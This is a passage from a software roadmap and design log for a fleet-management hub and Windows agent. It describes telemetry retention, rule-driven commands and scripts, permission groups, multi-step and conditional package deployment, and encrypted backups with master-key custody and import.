storage unit is unchanged, only the axis: a NIC is a 1 Gb/s card, the switch port is
100 Mb/s and the ISP sells 500 Mb/s, so a panel labelled MB/s was the one reading an
operator could not check against anything without dividing by eight. Disk keeps B/s, which
is how a disk is sold and how every other tool quotes it. Disk I/O is **summed across every
drive**, unlike network, which picks the single busiest adapter — LHM reports each disk
once, with none of the NDIS filter mirrors that would double-count a NIC. Its own toggle
(`metrics.collect_disk_io`), separate from `collect_disk`, so dropping the noisy per-second
rates doesn't also stop recording "is C: filling up".

**Storage cards (hub 1.31.0 + agent 3.10.0)** — one live tile per volume on the machine
page: fill bar, % occupied, used/total/free, amber at 80% and red at 90%. Live state rather
than a chart panel, because how many disks a machine has is per-machine and changes over
its life. **The GB has to come from the agent**: LHM reports storage used space only as a
percentage, with the absolute size nowhere in its sensor set, so `VolumeReader.cs` walks
`DriveInfo` and appends synthetic `/volume/<letter>` Data sensors to the ordinary sensor
block — no new `/api/report` field, and an older hub ignores them. A machine that isn't
sending them (an agent below 3.10.0) falls back to LHM's per-device
percentage and shows the bar without the GB line.

## ✅ 3. Settings: which sensors to read, data retention, etc.   ·   per-metric retention, cadence and the GPU/disk/network picks — **hub 1.120.0 + agent (next release)**

Done:
- `computer.primary_sensor_preference` — ordered CPU-temp sensor preference (+ per-machine
  override).
- `metrics.collect_cpu_load` / `collect_memory` / `collect_gpu` / `collect_disk` /
  `collect_disk_io` / `collect_network` / `collect_fans` / `collect_power` — per-metric
  collection on/off toggles.
- `data.retention_days`, `data.prune_interval_seconds`, `data.ingest_max_backdate_days`,
  `data.command_output_retention_seconds` — retention knobs.

Temperature alerts (hub 1.34.0, **retired in hub 1.80.0**): the hub used to evaluate a high
temperature itself, from a rolling **average** over `hub.high_temp_avg_window_seconds` against
`hub.high_temp_threshold`, on a 30 s thread (`app.evaluate_high_temp_once`), surfacing as
`alerts.KIND_HIGH_TEMP`. That was a second alerting engine sitting beside the rules engine,
expressing a condition the rules engine could already express — and, being fleet-wide, it was
the reason **per-machine alert thresholds** were listed here as a gap.

**It is now an ordinary rule.** `metric.cpu_temp >= N` held for the rule's `for_seconds` says
the same thing, can be targeted at some machines and not others, and can raise an alert, run a
command, ask the user, or notify — the whole action list, rather than the one hardcoded alert.
`for_seconds` replaces the rolling average and is *stricter*: it requires the condition to hold
continuously, so one dip below the threshold restarts the clock, where an average would have
absorbed it.

Upgrading hubs get a **disabled** rule named "High temperature", seeded by
`app.seed_high_temp_rule` from whatever the two retired settings held (falling back to 85 °C /
300 s), so nobody silently loses the alert they had — but somebody has to review and enable it.
Both settings are gone from the registry. `alerts.KIND_HIGH_TEMP` survives as a read-only kind
so alerts raised before the upgrade still render and can still be dismissed.

### The three gaps, closed · hub 1.120.0 + agent (next release)

This entry used to end "fold these in opportunistically". All three are now in.

**Per-metric retention.** One window per collection toggle —
`metrics.retention_days_cpu_load`, `..._memory`, `..._gpu`, `..._disk`, `..._disk_io`,
`..._network`, `..._fans`, `..._power` — pruned by `app.prune_metric_columns_once`, on the
same tick as the row prune and after it.

The shape that made this possible is **NULL, not DELETE**. A `readings` row is one sample:
temperature (the core metric, no toggle and no window of its own) plus twelve optional columns.
"Keep network for 7 days and temperature for 30" can therefore only mean blanking
`net_rx_bps`/`net_tx_bps` — and a NULL there is *already* what a metric whose collection
toggle is off stores, so the bucketing, the charts and the history endpoint needed no change to
read it. A metric turned off and a metric aged out look identical downstream, deliberately: in
both cases the honest answer is "not recorded".

0 means "follow `data.retention_days`" and is the default for all eight, so an untouched hub
prunes exactly as before. A window longer than the fleet-wide one is **dropped rather than
honoured** — the row is deleted there, so there is nothing to keep, and honouring it would
mean reporting a prune that never happens.

*Rejected:* one extra knob covering all non-temperature metrics. Cheaper, but it answers the
wrong question — the reason to shorten a window is that *this* metric is noisy, and the
grouping an operator already thinks in is the collection toggles'. *Also rejected:* deriving
each retention key from its toggle key by string surgery. One source of truth, but a derivation
that produced a key the registry lacks would fail in a background thread on the one hub that
set the value; `app.METRIC_COLUMN_RETENTION` is explicit and `tests/test_metric_retention.py`
pins it to the toggles instead.

**Sampling/reporting cadence.** `metrics.report_interval_seconds` (5) and
`metrics.sensor_interval_seconds` (10), both `agent=True`, replacing
`AgentConfig.IntervalSeconds` and `.SensorIntervalSeconds` as the numbers the telemetry loop
actually paces on. The sensor cadence is clamped up to the report cadence rather than refused:
a sensor block can only ride on a report, and "put it on every one" is a sensible thing to ask
for.

Neither touches liveness — the heartbeat is its own 10-second loop and it is what `last_seen`
and the offline window follow — and neither touches the watched-machine path, which stays at
1 Hz because that cadence exists to make a three-second spike visible. **The one thing to know:
an agent that predates these keys ignores them and keeps its compiled 5/10.** Nothing breaks,
but the setting silently does nothing on that machine until the fleet is updated, which is why
the help text says so.

**Sensor preference lists for GPU, disk and network.** `computer.gpu_temp_preference`,
`gpu_load_preference`, `disk_preference`, `network_preference`.

These are **hub-side, unlike the CPU one**, and that is the whole reason they were cheap: the
agent picks the CPU temperature, but GPU, disk and network are re-derived by the hub out of the
full sensor block on every read (`app.extract_diagnostics`). So they apply immediately to every
agent already in the field, including ones far too old to have heard of them.

The two GPU lists match a sensor name, as the CPU one does. Disk and network match a *hardware*
name, because the question there is which device: which of four drives, which of twenty-six
adapters. Both ship empty, meaning the behaviour that predates them — the first "Used Space"
in block order, and the busiest NIC. Busiest is a good heuristic and wrong exactly where it
matters: a Hyper-V switch bridged onto the office NIC carries the same traffic, and a docked
laptop has two adapters that trade places. A named device absent from a block falls back rather
than charting a gap.

*Rejected:* pushing these to the agent beside the CPU preference. It would have needed an agent
release to reach anything, for a pick the hub already re-does itself on every read.

---

## ✅ Rules: real command parameters + a Scripts library   ·   hub 1.81.0 + agent 3.32.0

Three things the rules editor could not express, all of which the engine behind it already
could.

**Commands now declare their parameters.** `fleet.COMMAND_PARAMS` describes what each command
type takes (name, kind, bounds, default), `fleet.validate_command_params` enforces it at the
rules boundary, and `GET /api/rules/variables` serves the catalog so the console renders the
fields instead of carrying a hand-kept list. Before this, `actionCard` offered seven of the
twelve permitted commands and **no parameter editor at all** — so choosing `run_script` queued a
command the agent rejected for having no script, and a restart's countdown was unreachable.
`install_driver` is served marked unavailable (its agent executor is a stub that always fails)
rather than dropped; `update_bios` moved into `RULE_FORBIDDEN_COMMANDS`, where it always
belonged — its `update_id` is minted per target per maintenance window, so a saved rule could
only ever replay a stale one.

**Scripts are a store.** `hub/scripts.py` + `/api/rules/scripts`, edited on a Scripts tab beside
Rules. A script has a reference name, a shell, a body, a timeout and declared **inputs** that the
referencing rule supplies. A rule points at one with the new `script` action and the body is
read at **fire time**, so editing a script changes what every rule using it runs. Deleting one a
rule references is refused with the rule names (409).

Deliberately NOT `fleet_favorites`, which is the same shape: favorites are writable with `view`,
which is safe only because *running* one needs a human holding `issue_commands`. A rule removes
the human, so writing a script needs `issue_commands` and reading a script's **body** does too —
listing is `view`, because the rules editor must offer the names.

**A message's answer can now be any action, with real parameters** — the four synthesised
choices are gone. `render_template` is applied to string command params at dispatch, and a
placeholder that cannot be resolved **skips the action** instead of running code containing the
literal word `unknown`; message text keeps the old behaviour, where "unknown" reads as missing
data rather than as an instruction.

**A rule can now ask once instead of on a timer.** `fire_once_per_match` (default off, so
nothing existing changes) fires on the TRANSITION rather than every `cooldown_seconds`. The
cooldown is a timer, which is the wrong shape for a condition that stays true: `sys.uptime_days
> 7` holds until somebody reboots, so the dialog returned every hour and clicking No bought the
person at the desk nothing. The latch is `last_fired_at >= matched_since` — note it is NOT
`last_fired_at IS NOT NULL`, because `_write_state` deliberately leaves that timestamp alone
when passed None, so it survives the condition going false. `matched_since` is what gets
cleared. New message rules also prefill a one-day snooze on the No answer.

**Agent 3.32.0** gives a rule-issued script a fresh shell per firing. `RunScriptExecutor` keys
its persistent session on `issued_by`, so every fire of one rule was reusing a single PowerShell
process complete with the last fire's working directory and variables.

---

## ✅ Foundation — Permission Groups

Built (hub 1.26.0). `permissions.py` (model, flask-free) + `permissions_web.py` (the
`Access` enforcement object + the admin API), a Permission Groups page, and the
capability/scope gates applied across every existing console route — machine list,
machine detail, history, daily summary, alerts, fleet status/commands/terminal output,
and settings. Live telemetry is scoped by Socket.IO room. `ALLOWED_EMAILS` is now the
break-glass superuser list, and login additionally accepts any permission-group member.

Delivered as specified below, with two implementation-level additions: a `scope_mode`
column (`list` | `all`) so a group can be fleet-wide without listing every machine —
this is also where roadmap #4's `ad_ou` mode plugs in — and machine lifecycle hooks
(`forget_machine` on delete, `rename_machine` on a duplicate-serial merge) so a merge
never silently drops a machine out of an operator's scope.

**Not yet done**: nothing consumes `remote_control`, `deploy_packages` or
`manage_backups` — they exist in the vocabulary so the features below have a gate
waiting for them. Machine-record administration (delete/merge/pin sensor/dismiss alert)
is gated on `manage_settings` rather than a capability of its own.

<details>
<summary>Original spec</summary>

Every planned feature below needs an access-control model tighter than today's flat
"any `ALLOWED_EMAILS` address is fully privileged." The requirement is org/site scoping —
e.g. the Hospital IT operator manages Hospital PCs, the HR IT operator manages HR PCs —
not just an admin/non-admin tier. This is a full access-control system, not a thin roles
layer, and nothing else on this roadmap can be meaningfully authorized without it.

**Model.**
- **Permission Group** = `{name, capabilities, machine_scope}`.
  - `capabilities`: granular toggles an Admin sets per group — `view`, `issue_commands`,
    `remote_control`, `deploy_packages`, `manage_backups`, `manage_settings`,
    `manage_permission_groups`. "Admin" is simply a group with the last capability, not a
    hardcoded special tier.
  - `machine_scope`: v1 = an explicit machine list per group. Designed to extend to
    "resolved from an AD OU/group" once AD integration (#4) lands, without changing the
    enforcement model.
- **Membership**: a user (by email/UPN) belongs to one or more groups; effective
  capabilities/scope = the union across their groups. `ALLOWED_EMAILS` becomes the
  **break-glass superuser list** — membership grants every capability over every machine,
  bypassing group scoping. This is both the bootstrap path (day one, before any group
  exists) and the safety net if group config is ever broken.
- **Enforcement is two-layered** everywhere a machine is touched: (1) is there a session
  (today's `login_required`), (2) a new `require_capability(cap)` + a per-call
  `machine_in_scope(user, machine)` check. Applies to writes (issuing a command) **and**
  reads (a Hospital tech shouldn't see HR's machines in a list, not just be blocked from
  acting on them).

**New tables** (same DB): `permission_groups (id, name, capabilities_json)`,
`permission_group_machines (group_id, machine)`, `permission_group_members (group_id,
email)` — the member row anticipates an `ad_group_dn` alternate key for AD integration,
without a later schema change.

**New UI**: a Permission Groups admin page (define groups, assign capabilities, assign
machines, assign members) — a first-class page, not a settings tab.

**Ripple effect**: touches nearly every existing `@login_required` route, not just new
ones — the dashboard, machine list, and history endpoints all need the read-scope filter
too. Budget for that explicitly when this becomes an implementation plan.

</details>

---

## ✅ 5. Deploy packages (PDQ-style)   ·   hub 1.27.0; multi-step hub 1.64.0 + agent 3.22.0; live steps + Abort hub 1.183.0 + agent 3.53.0

Built (hub 1.27.0). `packages.py` (model + blob store + scheduler, flask-free) +
`packages_web.py` (console API, agent payload download), a Packages page with a
Deployments tab and per-machine progress, and `DeployPackageExecutor` on the agent.
Delivered as specified below; the open parameters were resolved as:

- **Retry defaults**: 3 attempts, 15-minute backoff **doubling** per attempt (1x, 2x,
  4x…) — a machine off for the weekend shouldn't be retried every quarter hour. Both are
  `deploy.*` settings, and each deployment carries its own copy so changing the default
  never rewrites a policy an operator already agreed to.
- **Upload storage**: content-addressed at `<log dir>/packages/<aa>/<sha256>`, beside the
  database rather than in the source tree — the hub's own updater replaces that tree
  wholesale. Refcounted through `package_sources`, so two packages built from the same
  installer share one file and a blob is unlinked only when nothing points at it.
  `deploy.max_upload_mb` (512 default) is the quota.
- **Detection grammar**: exactly three kinds plus an explicit `none` opt-out —
  `file_exists`, `registry_value` (with an optional exact match), `installed_version`
  (against Windows' installed-programs list, both registry views). Unknown keys are
  dropped at validation, and a kind the agent doesn't implement fails closed.

Two implementation-level notes worth carrying forward:

- Command TTL expiry used to be **lazy** — only swept when an agent for that machine
  polled — so a deploy aimed at an offline machine would have waited forever. Expiry now
  has a heartbeat of its own (`fleet.expire_stale_commands`), which also fixes commands
  sitting `pending` in the console forever for a decommissioned box.
- The scheduler **claims a target before queueing its command**, not after. A crash
  between the two then costs one retry instead of installing the package twice.

**Not yet done**: the agent-side executor ships in source but needs an agent release
(version bump + `sign_release.py --sign-agent`) before the fleet actually gains it.

**Fixed in 3.9.0**: `DeployPackageExecutor` passed its line-oriented `Say()` straight to
`ProcessRunner`'s `onLine`, which already hands back newline-terminated text — so every
line of installer output was double-spaced in both the live console and the stored result
log, and when no live sink was attached (`onOutput == null`, so `onLine` was null) the
installer's output was dropped from the result entirely. `Say()` (our own messages, needs
terminating) and `Emit()` (already terminated) are now separate, and the deploy log is
covered by tests rather than eyeballed.

### Multi-step packages · hub 1.64.0 + agent 3.22.0

The original recipe was one command line, which covers an MSI and nothing else. A driver
pack is three programs: download a zip, unpack it, hand the folder to `pnputil`. Expressed
as one chained `cmd /c a && b && c` that is a single exit code for three programs — and
pnputil's dialect (259 is a clean run that simply ran out of INFs) does not survive being
merged with someone else's. So a package now carries an ordered **step list**, and payloads
are **named slots** the steps refer to.

- **Five step kinds**, held to that number for the reason the detection grammar is held to
  three: each is code the agent must implement and keep working. `run`, `powershell`,
  `winget`, `extract` (.zip), `pnputil`. `powershell` is the deliberate escape hatch —
  copy a file, poke the registry, restart a service — so the other four stay narrow instead
  of growing switches to cover every adjacent case. `packages.STEP_KINDS` is served to the
  editor with its catalog text, so adding one is a Python edit plus three catalog entries.
- **Payloads gained names** (`package_sources.name`, `UNIQUE(package_id, name)` replacing
  `UNIQUE(package_id)`) — the seam the original docstring said extra payloads would land
  on. Steps say `{drivers}`; an `extract` step binds its output folder for the steps after
  it. `{work}` is the attempt's own directory, and `{file}` still means the payload when
  there is exactly one, so every package written before this keeps its command line.
- **Unknown variables are refused at save time**, not at 2am on 200 machines. The grammar
  is `{lowercase_words}` only, so a literal MSI product code
  `{90160000-008C-0000-1000-0000000FF1CE}` is left alone rather than rejected — and a step
  that names a folder a LATER step produces fails, because bindings are checked in order.
- **A payload no step opens is refused**, the same rule as the old "`{file}` must appear
  somewhere": downloading a file to every machine and never opening it is always a mistake.
- **Per-step timeout and exit codes**, both defaulting to the package's. `pnputil` defaults
  to `{0, 259, 3010}`, resolved by the HUB so the editor can show an operator the set their
  driver step will be judged by — the 3010 lesson applied one layer down.
- **The first failed step stops the deploy** unless it is marked "carry on". Detection runs
  once at the end, because it is a claim about the package, not about a step.
- **The agent works in one directory per attempt**, under `%ProgramData%` (SYSTEM-owned,
  not `%TEMP%`), deleted whole on every path. `extract` is done with `System.IO.Compression`
  rather than by shelling out to `Expand-Archive`, so the zip-slip check on every entry is
  ours to make rather than someone else's to have made.

**Old agents fail closed, they do not half-run.** An agent that predates steps reads
`source` and `install_command`, so `build_command_params` emits a **legacy projection**: a
package with no steps goes out in exactly the old shape and runs correctly on every agent
in the field, and a package WITH steps deliberately offers no command to run
(`install_command: ""`, `source.kind: "multi"`). Such an agent fails the deploy with "no
install command" and the target retries until the update reaches it. The alternative —
running step one and reporting success — is the one outcome that would lie.

### Live step progress, Abort, Redeploy, Retry now · hub 1.183.0 + agent 3.53.0

What PDQ Deploy's status window does, mapped onto this queue. Per target the console shows a
derived **stage** -- scheduled, queued, *sent, waiting for the machine*, running, aborting,
waiting to retry, finishing, then the result -- and while it runs, **which step** it is on
(*Step 2 of 3 · Install drivers*). Expanded, every download, step and the detection check with
its state, exit code, duration and reason, and **one step's own log**, readable while it runs.

- **The agent reports steps; the hub never parses them out of the log.** The log already says
  `[deploy] step 2/5`, and reading it was the obvious shortcut -- rejected, because the stream
  is capped at 256k characters, pruned after a day, and worded by whichever agent build wrote
  it: the long, noisy, failing deploy an operator most needs to follow is the one whose markers
  fall off the end. Agent 3.53.0 posts one small event per phase transition to
  `POST /api/agent/commands/<id>/progress` (`packages.record_step_progress`).
- **The hub draws the step list from the recipe it sent** (`progress_skeleton`, read off the
  command's own params snapshot); the agent only says "ordinal n of this phase is now ok".
  Rejected: the agent sending its plan, a second copy of a document the hub already holds.
  The two must count downloads the same way -- file payloads only, in list order -- which is
  pinned by tests on both sides.
- **Keyed by command, not target** (`deployment_target_steps`), so a retry starts a clean list
  and the evidence of why attempt 1 failed survives attempt 2. Writes are idempotent and
  monotonic: a late or repeated event never reopens a finished phase.
- **Abort rides back on the progress answer.** The agent repeats its running event every ten
  seconds as a keepalive, and the answer carries `cancel` once an operator aborts; the agent
  cancels the step's token and ProcessRunner kills the tree, exactly as a timeout would.
  Rejected: an `abort` command (it queues behind, or races, the command it should stop, and
  needs a second executor slot) and a hub-to-agent socket (agents never accept connections).
  An in-flight target is FLAGGED, not cancelled, until the command really ends -- a row
  reading *cancelled* over a running installer is the lie `cancel_deployment` avoids -- and an
  abort that lands after the last step records *succeeded*, because that is what happened.
  An agent older than `MIN_PROGRESS_AGENT` (3.53.0) cannot hear an abort, so it is refused for
  a running target there rather than offered.
- **Keepalives do not wake consoles.** The route is in `changes.UNMARKED_RULES` and marks
  `deployments` itself only when a phase moved.
- **One step's log is a slice of the existing output stream**, between the chunk numbers the
  agent stamps on each event (`OutputStreamer.Mark()` numbers the buffered text at the
  boundary without a second POST racing the pump). No second copy of the text.
- **Redeploy stays on the same deployment** (`retry_deployment_failures` with a selection),
  for the reason the retry button always did: the history shows one deploy that reached 100%.
  Rejected: PDQ's new-deployment-per-redeploy. *Retry failures* is now limited to the
  caller's scope -- before, a scoped operator requeued every machine's failure.
- **PDQ's "Prioritize" became Retry now.** This scheduler has no concurrency queue to jump --
  every due target goes on the pass that finds it -- so the wait worth cutting short is the
  retry backoff. A deployment window is never overridden.
- **The scheduler is woken** by a new deployment, a retry, an abort and a deploy result
  (`wake_deploy_scheduler`), instead of waiting out its interval.

**Not done, deliberately (PDQ features left for later):** a *Waking* stage (the Wake-on-LAN
pass, #10, does not record which targets it woke), the Heartbeat trigger (deploy when a machine
comes online), nested packages, and step progress on the Android agent (it installs as before
and shows as plain *Running*). Package conditions followed in hub 1.187.0, below.

### Package conditions -- If / Else, Stop, download conditions · hub 1.187.0 + agent 3.54.0

The driver rollout that started it: *on a Latitude install this pack, on a ThinkPad that one,
on anything else stop*. Operators were writing that as one PowerShell step, and every machine
downloaded every model's pack to use one of them.

- **An `if` step holds a condition and two nested lanes, `then` and `else`;** an *Else if* is an
  If inside an Else. A **`stop`** step ends the deploy as a success ("nothing to do here", which
  also skips detection -- the package has just said the software is not meant to be there) or a
  failure with a message. A payload's **`only_if`** downloads it only where its condition
  holds. Ifs nest four deep; `MAX_STEPS` (now 60) counts every step in the tree.
- **The condition language is the rules engine's AST**, unchanged -- `rules.py`'s operators,
  case-insensitive text equality, wildcard `matches`, Kleene and/or/not -- so "is" means the
  same thing on the Rules page and in a package. `package_conditions.py` adds only a `version`
  kind (10.0.9200 below 10.0.22631, which text comparison gets backwards) and **probe** leaves
  (file / registry / installed program, shaped exactly like detection rules, plus a PowerShell
  check: exit 0 true, 1 false, anything else unknown). `rules.py` itself is untouched, so no
  alert rule's behaviour moved. Rejected: a new expression language (two meanings of `==` in one
  console), and per-step "only when" flags (no Else, no nesting, and the user asked for real
  If / Else).
- **Evaluated on the machine, live.** The hub's `machine_info` is read once at agent start and
  goes stale across a motherboard swap or a re-image; a driver pack has to match the hardware
  in the chassis now. The agent reads its own facts lazily (`WindowsMachineFacts`), and the hub
  ships only what it alone knows -- AD and custom fields -- in `params.facts`. Rejected:
  hub-side evaluation with a pre-pruned step list. It would have run on every agent already in
  the field, but on stale data, and it cannot answer the file / registry / PowerShell
  questions at all.
- **Unknown never quietly becomes Else.** An If whose condition the machine cannot answer
  fails the step ("could not decide"), because the generic pack landing on every machine whose
  WMI had a bad day is the failure this feature most must not have. `on_unknown: "else"` is the
  operator saying otherwise, per If; `continue_on_error` on the If skips both lanes.
- **`hw.model_name` is for Lenovo.** Its `Win32_ComputerSystem.Model` is the machine-type code
  (`21HD0012US`); the name an operator thinks in is `Win32_ComputerSystemProduct.Version`. The
  hub does not store it, so the console's preview says so rather than guessing.
- **Depth-first numbering is the progress ordinal.** An If, then its Then steps, then its Else
  steps, then what follows -- `packages.iter_steps` on the hub, `PackageStepRunner` on the agent,
  pinned on both sides. The lane not taken is still counted and reported `not_run` (a new
  state, distinct from `skipped`, which already meant "failed and carried on"), or every later
  step would land on the wrong row. *Step n of m* counts only what will run.
- **Variables follow the branches.** A name bound in only one lane is not bound after the If,
  unless the other lane ends in Stop. `{model}`, `{model_name}`, `{manufacturer}`, `{sku}`,
  `{os_build}`, `{arch}` and `{hostname}` are the machine's own values for any step; an
  unreadable one fails the step rather than reaching a path as a literal brace pair.
- **An agent older than 3.54.0 is refused at dispatch** (`MIN_CONDITIONS_AGENT`), with both
  versions in the reason, instead of being sent a job it would download every payload for and
  then fail on.
- **Preview.** *Test on a machine* in an If card evaluates the condition against the hub's copy
  of that machine's facts, each clause with its actual value; machine checks read "checked on
  the machine". Gated on `deploy_packages` plus the machine's scope.

**Not done:** conditions on the Android agent (Android packages refuse If, Stop and download
conditions), and `hw.model_name` in the hub's inventory (only the agent reads it).

---

## ✅ 1. Backups via HTTPS   ·   1a hub 1.28.0, 1b hub 1.30.0 + agent 3.9.0, manual runs + offline catch-up hub 1.32.0, cancel hub 1.33.0, **import an existing master key hub 1.117.0**

**1a. Hub database** — ✅ built. `backups.py` (envelope, destinations, snapshot/rotate
scheduler — flask-free) + `backups_web.py` (console API), a Backups page, `backup.*`
settings, and `restore_backup.py`. Delivered as specified below; the open parameters were
resolved as:

- **Retention/rotation**: count-based, `backup.hub_keep_generations` (14 default = two
  weeks at the default daily cadence). Rotation reads the **remote listing**, not a local
  record, and orders by object key — every key is timestamp-prefixed, so "newest N" is a
  lexicographic sort and never depends on S3's and WebDAV's disagreeing mtime formats. A
  generation deleted by hand stays deleted; `keep < 1` is refused rather than treated as
  "empty the bucket".
- **Chunking**: 4 MiB AES-256-GCM chunks, nonce = per-artifact random prefix ‖ counter.
  The AAD binds `sha256(header) ‖ counter ‖ final-flag`, so header edits, reordering and —
  the likely one — **truncated uploads** all fail closed. No resumable upload in 1a: the
  artifact is built to a temp file and PUT in one shot, because a partial object in the
  bucket looks exactly like a good one to the next rotation pass. Resumability is a #1b
  concern, where files are per-machine and links are worse.
- **S3 signing**: SigV4 written out in ~100 lines of stdlib `hmac` rather than taking
  botocore (~80 MB) onto a hub whose whole sparse install is 0.3 MB. Verified in
  `tests/test_backups.py` against AWS's own published vectors. `sigv4_presign()` is the
  same signer in query-string form — unused by 1a, and there precisely so #1b can hand a
  machine a PUT URL scoped to `<prefix>/machines/<machine>/` without it ever holding the
  master credential.

**The key-custody story, designed explicitly** (the roadmap flagged it as the sharpest
edge, so it is not left implicit):

- `BACKUP_MASTER_KEY` lives in `.env` — generated once, never in the `settings` table,
  never in the database it protects. Each artifact carries its own random data key wrapped
  by it, so no two artifacts share a key stream.
- Destination **credentials** are encrypted with that master key into a sidecar file
  (`backup_secrets.json`), keyed by destination id (which is the AAD, so a credential blob
  copied between destinations fails rather than authenticating somewhere unintended).
- **`restore_backup.py` needs the key and the file, and nothing else** — no hub, no
  database, no network. That is the only form of "we can restore" that survives losing the
  server, and it is why the tool ships in `HUB_RUNTIME_FILES`.
- The console **nags until a human confirms the key is stored off the machine**
  (`master_key.escrowed_at`), because a hub happily uploading backups nobody can decrypt
  looks identical to a hub that is working. Every reveal is audited.
- **A key can be imported, not only generated** — `POST /api/backups/key/import`, added
  hub 1.117.0. See the subsection below; it is the half of key custody that was missing.

### Importing an existing key · hub 1.117.0

Generation was the only way a key ever got into a hub, and that turned out to be a hole
rather than a simplification. A hub reinstalled in a new folder, moved to a new server, or
restored from a VM image without its `.env` comes up with no key, generates a fresh one at
the first backup, and from that moment cannot read a single archive the previous
installation wrote — while the operator is standing there holding the key that opens them.
The console's answer was "run `restore_backup.py` by hand, every time, forever", which is
the escape hatch working as designed and the console failing at its job. This happened in
the field, which is why it is here.

So: **Tools → Backup → Use an existing key**, offered beside *Create* rather than behind
it, because an operator whose only button says "Create" presses it, and pressing it is the
irreversible half.

Decisions worth carrying:

- **Replacing needs the caller to send back the key_id it is discarding**
  (`replace_key_id`), not a bare `replace: true`, and the refusal names that key_id.
  Consent lives in `backups_web.py`, not in `backups.py` — the model half does what it is
  told, and "are you sure" is an HTTP-layer concern. The key_id is on screen at the moment
  of deciding because "which archives am I about to stop being able to read" is the only
  question that matters and the key_id is the only safe form of the answer — and naming it
  is what makes the confirmation mean something. A flag confirms the act, a value confirms
  the target: with a flag, a key that changed between the page rendering its warning and
  the operator clicking Save (a second tab, a second admin, a retried request) would be
  discarded by a confirmation that named a different key, and nobody would ever see which
  one went. Same rule as `wipe.confirm_wipe`, checked against the machine name rather than
  a checkbox, for the same reason.
- **The confirmed key_id is checked where the key is written, under one lock · hub
  1.127.1.** Sending the key_id back only moves the question; it does not answer it unless
  the check and the write cannot be separated. The route read the current key_id and
  `import_master_key` re-read it a few lines later, and the hub serves Socket.IO with
  `async_mode="threading"`, so two console tabs importing at once could interleave between
  those two reads and discard a key whose key_id was never on either operator's screen --
  precisely the failure the confirmation exists to prevent, just narrower. So
  `import_master_key` now takes the confirmed `expect_key_id` and compares it against the
  key it is about to replace, inside the same `threading.Lock` that guards the read, the
  `.env` write and the re-wrap; `ensure_master_key` takes the same lock, because a
  first-backup generation racing an import is the same window. A mismatch is
  `KeyConfirmationStale`, answered as 409 with the key_id the hub actually holds, so the
  console can re-render its warning against the real key rather than retrying blind. Its
  own class rather than a bare `ValueError` because `refusals.refuse` would flatten it to
  400, and "you confirmed against a key that is no longer there" is a conflict the operator
  resolves by looking, not a malformed request. The route sends what it saw on **every**
  import, not only on the ones it asked about: a first import into an empty hub and a
  re-import of the configured key ask nothing, so skipping the check there would leave the
  same failure a door open -- and the one where nobody was shown a warning at all is the
  worse half. `None` means "I saw no key", which is checked like any other claim.
- **A credential store that cannot be written after the key changed is reported, not
  raised.** The `.env`-first ordering below rules out the other half of that window, not
  this one. By then `.env` already says the import happened and the next restart will
  agree, so a refusal would tell the operator it did not and send them round to import
  again while the real problem sits in `log_dir`. It comes back as `credentials_error` in
  the 200, with the exception's detail logged rather than returned — a filesystem path in
  a success response is the same flow CodeQL was right about in `_key_state`.
- **The credential store is re-wrapped in the same step** (`rewrap_secrets`). Destination
  credentials are sealed with whatever master key was current when they were typed, so a
  hub that swapped keys without this would keep running its schedules and fail at the next
  upload with "encrypted with a different master key" — which reads like a storage fault,
  days later, rather than like the thing the operator just did. Rows the old key cannot
  open are carried across untouched and *counted*, not dropped and not fatal: a single dead
  destination must not block the import, and an operator who is not told will read the
  eventual failure as the import having broken their backups.
- **Importing satisfies the escrow acknowledgement.** The nag asks whether the key exists
  anywhere other than this server; a key an operator typed in demonstrably does, since that
  is where it came from. Leaving the banner red would have it calling a safely-held key
  unsafe, which is how a warning stops being read.
- **Ordering: `.env` first, then the secret store.** `.env` is the write that actually
  fails — ACL'd to SYSTEM by `envfile.protect()`, under `Program Files` on a real install —
  so failing there leaves nothing changed at all. The reverse order would leave every
  credential sealed under a key the hub does not have.
- **Rewritten in place through `envfile.set_vars`, not appended** the way
  `ensure_master_key` does. A second `BACKUP_MASTER_KEY` line leaves python-dotenv to pick
  a winner — it picks the last — which works right up until somebody reads the file and
  believes the first.
- **Rejected: rotation** (keep both keys, re-encrypt existing archives in the background).
  It is a different feature with a different risk: it means holding two keys, rewriting
  every generation at every destination, and a half-finished pass leaving a bucket whose
  archives need whichever key each happened to get. Import is a *correction* — this hub is
  adopting the key its archives were always encrypted with — and correction needs none of
  that. Revisit only if "this key may be compromised" ever becomes a real request.
- **Rejected: reading the old `.env` off disk for them.** Tempting after a reinstall, since
  the previous install directory is usually still there, but it means the console guessing
  at paths outside its own state root and reading secrets out of them, and it does nothing
  for the operator whose old server is gone. Pasting the key is one step and works in every
  case.

Two implementation-level notes worth carrying forward:

- `manage_backups` gets its own narrow write path to the four `backup.*` settings
  (`PUT /api/backups/schedule`, allow-listed from `settings.BACKUP_SCHEDULE_KEYS`).
  Otherwise arming a schedule would have required `manage_settings` — i.e. the whole
  point of a narrow capability, undone.
- Backups are **not machine-scoped**, deliberately: a hub database backup is the entire
  hub, so there is no coherent way to hand it to an operator who sees nine machines out
  of forty. `manage_backups` should be read as "can eventually read everything, via a
  restore". #1b's per-machine file backups *do* get the usual `access.in_scope()`
  treatment.

**Also fixed here** (found while wiring this up): `packages.py` and `packages_web.py` were
never added to `HUB_RUNTIME_FILES`/`$HubRuntimeFiles` in 1.27.x, so a sparse hub install
or self-update fetched neither and the hub died on import at startup. Both lists now carry
every module `app.py` imports, and both say why.

**1b. Per-PC file backups** — ✅ **built, both directions (hub 1.30.0 + agent 3.9.0).** A
machine is configured, previewed, scheduled, walked, snapshotted, encrypted and uploaded;
and an operator browses what landed and pushes any of it back — onto the same machine or a
replacement. `restore_backup.py` remains the hub-independent path and now opens machine
archives too (`--list` / `--extract`).

**Agent side — shipped.** The file-backup executor reached the fleet in agent 3.9.0, and
the restore half in 3.10.0.

**Built:**

- **`backup_paths.py` — the include/exclude grammar**, and the reason this feature is
  usable at all. `%Users%` — spelled `%User%` if that reads better, the two are the same
  token — fans out to every real profile (skipping Public/Default/service accounts), so one
  pattern covers everyone including whoever signs in next week, and `%User%\Scripts` covers
  a custom per-user folder. Note that `%User%` deliberately does NOT mean "the logged-on
  user": backups run as SYSTEM on a schedule with nobody signed in, so such a token would
  resolve to the service profile and silently back up one person's folder on a shared PC. Crucially
  `%Desktop%`/`%Documents%`/… resolve through each user's *User Shell Folders* registry, so
  they follow **OneDrive Known Folder Move** — a literal `C:\Users\bob\Desktop` on a
  KFM-enabled machine is an empty stub, and backing that up nightly while reporting success
  is exactly the failure this feature exists to prevent. **An unknown token is refused, not
